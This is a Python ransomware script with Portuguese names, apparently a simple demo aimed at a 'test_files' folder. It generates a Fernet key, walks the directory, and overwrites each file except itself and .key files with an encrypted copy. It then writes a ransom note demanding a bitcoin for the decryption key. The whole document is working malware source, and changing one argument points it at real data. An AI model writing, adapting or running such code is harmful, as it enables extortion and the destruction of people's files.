import os

from cryptography.fernet import Fernet




def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

def finder_files(dir):
    lista = []
    for raiz, _, arquivos in os.walk(dir):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


#resgate dos dados
def criar_mensagem():
    mensagem = """
    Seus arquivos foram criptografados!
    Para descriptografá-los, você precisa da chave de descriptografia.
    Mande um bitcoin para ******************, para recuperar os dados.
    """
    with open("LEIA_ISSO.txt", "w") as file:
        file.write(mensagem)

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = finder_files("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem()

if __name__ == "__main__":
    main()